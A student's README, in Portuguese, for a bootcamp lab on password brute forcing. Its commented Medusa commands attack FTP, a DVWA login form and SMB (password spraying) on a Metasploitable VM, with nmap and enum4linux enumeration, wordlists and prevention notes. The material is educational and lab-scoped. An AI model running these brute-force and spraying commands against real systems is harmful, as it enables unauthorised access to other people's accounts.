# Resposta ao desafio de cibersegurança

**Aluno: Hudson Ribeiro Barbara Junior**  
Santander Cibersegurança do Zero à Prática - DIO

## Minha resposta e minha jornada

Estudei os conteúdos relacionados ao desafio e organizei nesta entrega minhas explicações, opiniões e conclusões. A parte prática foi impedida pela **insuficiência de recursos do computador para executar as máquinas virtuais**. Por isso, utilizei a alternativa de documentação detalhada permitida no enunciado.

Meu foco é compreender o método: identificar o serviço, organizar as combinações e confirmar o que uma resposta demonstra. Considero esse entendimento essencial para justificar uma medida de proteção.

## Arquivo de resposta

- [Resposta completa em PDF](docs/Resposta_Desafio_Hudson.pdf)
- [Resposta editável em Word](docs/Resposta_Desafio_Hudson.docx)
- [Resposta para leitura no GitHub](docs/RESPOSTA.md)
- [Trilha dos 19 cursos estudados até a atividade](docs/TRILHA_ESTUDADA.md)

A resposta registra minha jornada até este desafio, minha interpretação dos cenários FTP, DVWA e SMB e as medidas de prevenção que considero prioritárias. Os anexos contêm os detalhes técnicos. Não se apresentam resultados práticos de autenticação, pois o laboratório não pôde ser executado no equipamento disponível.

## Minha jornada até este desafio

O recorte abrange os **19 cursos anteriores** ao projeto **Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux**, na sequência apresentada na trilha. A resposta desenvolve uma reflexão individual sobre cada um desses cursos e sua ligação com a atividade atual.

| Bloco estudado | Cursos anteriores ao projeto |
| --- | --- |
| Potencializando Sua Jornada com Inteligência Artificial e Agentes | 5 |
| O Essencial Sobre Linux e Máquinas Virtuais | 5 |
| Fundamentos de Cibersegurança | 4 |
| Pentest e Análise de Vulnerabilidades | 5 |

Os temas incluem IA moderna, chatbots, copilotos, agentes, engenharia de prompts, DIO Agent, instalação e acesso remoto ao Linux, arquivos, usuários, fundamentos de segurança, redes, Deep Web e anonimato, pentest, coleta e análise, engenharia social, varredura e enumeração. Os nomes completos estão na [trilha estudada](docs/TRILHA_ESTUDADA.md). A formação de referência é o [curso da DIO](https://web.dio.me/track/bootcamp-santander-ciberseguranca-do-zero-a-pratica).

## Ambiente compreendido

| Elemento | Função no desafio |
| --- | --- |
| Kali Linux | Estação de auditoria |
| Medusa | Automação de tentativas por módulo |
| Metasploitable 2 | VM vulnerável de treinamento |
| DVWA | Aplicação do exercício web |
| VirtualBox | Execução e rede das duas VMs |

A rede estudada é Host-only, sem conexões externas adicionais na fase de teste. Ela permite comunicação entre as VMs e o hospedeiro, diferentemente de Internal Network. O IP `192.168.56.20` dos exemplos é ilustrativo.

## Exemplos técnicos comentados

Os exemplos abaixo complementam a resposta; não são registros de execução. Antes de uma reprodução, é necessário conferir o alvo autorizado, os módulos instalados, o caminho do formulário e as contas de teste.

### Preparação

```bash
medusa -d
medusa -M ftp -q
medusa -M web-form -q
medusa -M smbnt -q
nmap -sT -sV -p 21,80,139,445 192.168.56.20
```

### FTP

```bash
medusa -h 192.168.56.20 \
  -U wordlists/usuarios_ftp.txt \
  -P wordlists/senhas_ftp.txt -M ftp -t 1
```

Com duas contas e quatro senhas, o planejamento contém oito pares distintos. A confirmação seria uma sessão manual da mesma identidade, com ações de leitura autorizadas e senha no prompt. Uma porta aberta não comprova credencial vulnerável.

### DVWA

```bash
medusa -h 192.168.56.20 -u admin \
  -P wordlists/senhas_web.txt -M web-form -t 1 \
  -m FORM:"dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=SESSAO_LOCAL; security=low"
```

O exemplo trata da página Brute Force em Low, com sessão externa válida. `SESSAO_LOCAL` é um marcador explicativo para o cookie da própria VM. As quatro candidatas para admin representam quatro pares. HTTP 200 e ausência do texto de falha não confirmam o acesso; é preciso conferir o conteúdo protegido e a sessão.

### SMB e enumeração

```bash
enum4linux -U 192.168.56.20
```

```bash
medusa -h 192.168.56.20 \
  -U wordlists/usuarios_smb.txt -p 'Lab@2026' \
  -M smbnt -m GROUP:LOCAL -t 1
```

O exemplo utiliza três contas e uma senha, formando três pares previstos em uma rodada de password spraying. A lista é didática e não representa usuários efetivamente enumerados. A validação deve distinguir autenticação, convidado e permissão no compartilhamento.

## Wordlists incluídas

| Arquivo | Conteúdo e finalidade |
| --- | --- |
| `wordlists/usuarios_ftp.txt` | Duas contas candidatas para FTP |
| `wordlists/senhas_ftp.txt` | Quatro senhas didáticas para FTP |
| `wordlists/senhas_web.txt` | Quatro candidatas para admin no formulário |
| `wordlists/usuarios_smb.txt` | Três identidades de exemplo |
| `wordlists/senha_spray.txt` | Uma senha candidata para a rodada SMB |

Cada entrada ocupa uma linha. As listas não utilizam dados vazados; as contas fictícias precisariam ser conferidas no laboratório. A opção `-t 1` limita concorrência, sem definir intervalo entre logins. `-r` se refere a repetição de conexão.

## Minha síntese sobre prevenção

Eu priorizaria retirar padrões inseguros, restringir o alcance dos serviços e confirmar se as proteções funcionam. Para mim, uma conclusão técnica precisa ligar a evidência ao comportamento da conta e do serviço.

As medidas incluem também a correlação de falhas entre contas e a revisão de permissões. As opiniões e justificativas estão desenvolvidas no arquivo de resposta, com apoio da documentação oficial.

## Correspondência com a atividade

| Parte do desafio | Como foi respondida |
| --- | --- |
| Documentar os conhecimentos e a jornada | Reflexões em primeira pessoa e síntese dos estudos |
| Compreender Kali, Medusa e o ambiente | Explicação das ferramentas e da rede |
| FTP, DVWA e SMB com enumeração | Análise dos três cenários e anexos comentados |
| Wordlists, comandos e validação | Arquivos didáticos e critérios de confirmação |
| Recomendar prevenção | Prioridades fundamentadas na resposta |
| Compartilhar no GitHub | README e documentação organizados para publicação |

## Referências

A seção final da [resposta completa](docs/RESPOSTA.md#referências) reúne o link do curso e as fontes técnicas oficiais. A sequência dos 19 cursos foi obtida nas páginas da trilha fornecidas para contextualizar a atividade. A pasta [images](images/README.md) explica a situação da parte prática.
